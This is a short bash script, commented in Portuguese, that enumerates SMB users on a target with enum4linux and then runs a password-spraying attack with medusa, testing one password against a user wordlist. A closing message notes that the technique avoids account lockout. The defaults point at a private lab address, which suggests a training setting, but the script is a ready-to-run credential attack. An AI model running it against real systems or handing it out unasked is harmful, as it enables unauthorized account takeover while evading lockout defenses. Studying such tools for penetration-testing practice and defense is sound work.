#!/bin/bash
# Enumeração de usuários + password spraying em SMB
# Uso: ./password_spray_smb.sh <IP_ALVO> <SENHA_UNICA>

ALVO=${1:-192.168.56.20}
SENHA=${2:-'Senha123'}
USERS="../wordlists/users.txt"

echo "[*] Enumerando usuários SMB em $ALVO ..."
enum4linux -U "$ALVO"

echo "[*] Realizando password spraying com a senha '$SENHA' contra a lista de usuários ..."
medusa -h "$ALVO" -U "$USERS" -p "$SENHA" -M smbnt -t 2

echo "[*] Finalizado. Password spraying reduz o risco de lockout por testar 1 senha em vários usuários."
